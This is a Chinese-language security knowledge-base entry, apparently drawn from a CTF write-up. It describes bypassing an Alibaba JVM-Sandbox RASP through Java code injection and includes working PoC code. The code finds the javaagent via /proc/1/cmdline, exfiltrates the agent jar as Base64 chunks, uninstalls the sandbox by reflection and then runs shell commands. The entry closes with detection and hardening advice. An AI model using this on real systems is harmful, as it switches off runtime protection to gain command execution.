---
id: web-java-rce-jvm-sandbox-agent-launcher-uninstall-rasp-bypass
title: Alibaba JVM-Sandbox RASP 绕过：无 import 场景用全限定名读 /proc/1/cmdline 发现 -javaagent，dump agent.jar 分析后反射调用 AgentLauncher.uninstall 卸载 sandbox 再执行命令
type: scenario
domain: web
path: web/java/rce
technique: jvm-sandbox-agent-launcher-uninstall-rasp-bypass
tags:
- java
- rasp
- jvm-sandbox
- agent
- bypass
- reflection
- command-execution
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1146
  verified_at: '2026-12-13T10:54:34+08:00'
  notes: 已对照原文全文与2张图片核对；无 import 全限定名侦察（/proc/1/cmdline 见 javaagent、ZipInputStream 列 jar、Base64 分块外带 agent.jar）与 AgentLauncher.uninstall 源码及反射调用均一致；图1 证实卸载成功输出，图2 仅展示卸载后 exec 代码未显示输出，按原文成功声明记录；JNI 路线原文明确未打通，仅列入变体未单独建卡；PoC 未复跑
url: /docs/web/java/rce/web-java-rce-jvm-sandbox-agent-launcher-uninstall-rasp-bypass/
draft: false
kb_aliases:
- JVM-Sandbox 卸载
- AgentLauncher.uninstall
- Java agent RASP 绕过
- /proc/1/cmdline 发现 javaagent
- 无 import 表达式 payload
- sandbox-agent.jar 反编译
---

## 一句话结论

在只能提交 Java 代码片段、不允许 import 的注入点里，用全限定类名（`java.io.FileReader`、`java.util.zip.ZipInputStream`、`java.util.Base64`）完成侦察：读 `/proc/1/cmdline` 看到 `-javaagent:/home/ctf/sandbox/lib/sandbox-agent.jar`，列出沙箱目录并把 agent.jar 按块 Base64 外带，反编译确认是 Alibaba JVM-Sandbox 后，直接反射调用沙箱自身的 `com.alibaba.jvm.sandbox.agent.AgentLauncher.uninstall("default")` 卸载 sandbox（RASP）模块，之后再执行 `Runtime.exec` 不再被拦截，成功拿到命令执行。

## 原理

- **RASP 以 javaagent 嵌入**：Java RASP 常以 `-javaagent:agent.jar` 形式在进程启动时由 `premain` 注入插桩；agent 的 jar 路径可从 `/proc/1/cmdline`（或 `sun.java.command`/`java.class.path`）读到。本篇目标用 Alibaba JVM-Sandbox 作为沙箱/RASP 底座。
- **不许 import 不影响利用**：Java 代码里类可以写全限定名，`java.lang.Runtime.getRuntime().exec(...)`、`java.io.FileReader`、`java.util.zip.ZipInputStream`、`java.util.Base64.getEncoder()` 均可用；限制 import 只是让 payload 更冗长，不构成实质防护。
- **管理面绕过（本篇手法）**：JVM-Sandbox 的 agent 入口类 `com.alibaba.jvm.sandbox.agent.AgentLauncher` 提供 `public static uninstall(String namespace)`：它从 `sandboxClassLoaderMap` 取出对应命名空间的 `SandboxClassLoader`，反射调用 `ProxyCoreServer.destroy()` 关闭服务并 `closeIfPossible` 关闭类加载器。凡是被该 namespace 加载的 sandbox core/模块/插桩逻辑即整体卸载，RASP 的 hook 不再生效。
- **为什么进程内能调到**：AgentLauncher 由 agent/系统类加载器加载，业务代码的 `Class.forName`（或上下文类加载器）通常能解析到；`uninstall` 是 public static，无需 `setAccessible`，`invoke(null, "default")` 即可（namespace 与沙箱配置默认值一致时）。
- **防空结果的侦察方法**：先用 `FileReader("/proc/1/cmdline")` 确认有 agent；用 `ZipInputStream` 遍历 `/app/app.jar` 条目发现 `/home/ctf/sandbox/lib/sandbox-agent.jar`；再用 `BufferedInputStream` 每 1024 字节读取、`Base64.getEncoder().encodeToString` 逐块打印，把整个 agent.jar 外带（每块独立编码，落地时逐块 decode 后按序拼接）。
- **为什么成立（本质）**：RASP 的防护逻辑与其管理 API 在同一 JVM 内，攻击者一旦获得任意 Java 代码执行，就能调用 agent 自己的卸载/关闭入口；沙箱类加载器关闭后，被插桩的敏感方法恢复原样。

## 触发条件

- 目标 JVM 以 `-javaagent` 加载 JVM-Sandbox 系沙箱/RASP（进程 cmdline 或类路径可见 `sandbox-agent.jar`）。
- 攻击者已有任意 Java 代码执行（表达式注入、模板、JSP、反序列化等），且允许使用全限定类名（通常都允许）。
- AgentLauncher 对业务/上下文类加载器可见；namespace 与卸载目标一致（默认 `default`）。
- 若 RASP 对卸载 API 做了隔离或加固，需改走其他绕过路径（见变体）。

## 利用步骤

1. 用 `FileReader("/proc/1/cmdline")` 读取启动参数，确认存在 `-javaagent:.../sandbox-agent.jar`。
2. 用 `java.io.File` 列沙箱目录，用 `ZipInputStream` 列 `/app/app.jar` 条目，定位 agent.jar / 业务 jar。
3. 用 `BufferedInputStream + Base64` 分块把 `sandbox-agent.jar` 外带，本地还原后反编译（FernFlower/IDEA）查看 `AgentLauncher` 与 `uninstall` 实现。
4. 反射调用卸载：`Class.forName("com.alibaba.jvm.sandbox.agent.AgentLauncher").getDeclaredMethod("uninstall", String.class).invoke(null, "default")`。
5. 打印确认卸载成功后，执行 `java.lang.Runtime.getRuntime().exec("ls")` 并读取输出，验证命令执行恢复。

## PoC

```java
// 1) 侦察：进程 cmdline 里的 javaagent
try {
    java.io.FileReader fr = new java.io.FileReader("/proc/1/cmdline");
    java.io.BufferedReader br = new java.io.BufferedReader(fr);
    String line;
    while ((line = br.readLine()) != null) System.out.println(line);
    br.close();
} catch (java.io.IOException e) { e.printStackTrace(); }
// 输出含：-javaagent:/home/ctf/sandbox/lib/sandbox-agent.jar

// 2) 列 app.jar 条目 / 外带 agent.jar（按 1024 字节块独立 Base64）
try {
    java.util.zip.ZipInputStream zis = new java.util.zip.ZipInputStream(
        new java.io.FileInputStream("/app/app.jar"));
    java.util.zip.ZipEntry entry;
    while ((entry = zis.getNextEntry()) != null) { System.out.println(entry.getName()); zis.closeEntry(); }
    zis.close();
} catch (java.io.IOException e) { e.printStackTrace(); }

// 3) 卸载 sandbox（JVM-Sandbox 自身管理 API）
try {
    Class<?> agentLauncherClass = Class.forName("com.alibaba.jvm.sandbox.agent.AgentLauncher");
    java.lang.reflect.Method uninstallMethod =
        agentLauncherClass.getDeclaredMethod("uninstall", String.class);
    uninstallMethod.invoke(null, "default");
    System.out.println("Sandbox 卸载成功！");
} catch (Exception e) { e.printStackTrace(); }

// 4) 恢复命令执行
try {
    Process process = java.lang.Runtime.getRuntime().exec("ls");
    java.io.BufferedReader reader = new java.io.BufferedReader(
        new java.io.InputStreamReader(process.getInputStream()));
    String line;
    while ((line = reader.readLine()) != null) System.out.println(line);
    process.waitFor();
} catch (Exception e) { e.printStackTrace(); }
```

原文截图验证：调用 uninstall 后输出 `class com.alibaba.jvm.sandbox.agent.AgentLauncher` 与 `Sandbox 卸载成功！`，随后 `Runtime.exec("ls")` 正常执行。

## 变体与关联

- **JNI/native 绕过（本篇尝试但未打通）**：先下载 `.so`，再反射 `Runtime.load0(Class, String)` 加载 native 库，在 C 层执行命令以绕开 Java 层 hook；原文在该环境因 WAF 未能成功。另有已验证的 native 内存补丁/FFM 路线见 `web-java-rce-native-rasp-proc-self-mem-string-patch-load-so`、`web-java-rce-ffm-native-system-rasp-bypass`。
- **同类「管理面关防」手法**：OpenRASP 可用反射改写 `Config.disableHooks`/`hookWhiteAll+cloudSwitch` 或 `HookHandler.enableHook`（`web-java-rce-openrasp-disablehooks-reflection`）；通用思路都是反编译 agent jar，找到检测前的放行条件或关闭/卸载入口，再从进程内调用。
- **其他绕过维度**：换线程/清调用栈上下文（`web-java-rce-rasp-http-thread-context-new-thread-bypass`）、直接反射 `ProcessImpl.create`、Unsafe 分配 `UNIXProcess` 等，均针对 hook 点而非卸载 agent。
- **边界**：卸载 API 若被移到业务加载器不可见的隔离模块、或卸载受 token/鉴权保护，此法失效；namespace 不是默认值时需对齐；agent 版本差异可能改变类名/方法签名。

## 检测与防御

- **加固**：把卸载/管理 API 放进业务类加载器不可见的隔离模块（JDK 9+ 模块封装、独立 ClassLoader），卸载操作要求 token 或外部管理通道；对 `AgentLauncher` 等类做反射访问监控。
- **检测**：业务进程内出现对 `com.alibaba.jvm.sandbox.*`、`AgentLauncher` 的 `Class.forName`/反射调用；读取 `/proc/*/cmdline` 或对 agent.jar 的 ZipInputStream/Base64 批量输出；RASP 突然失效（此前被拦的 exec 恢复）。
- **缓解**：最小权限运行、限制出网（阻断 agent.jar 外带与环境交互）、部署带自保护的商业 RASP、定期校验 agent 状态。
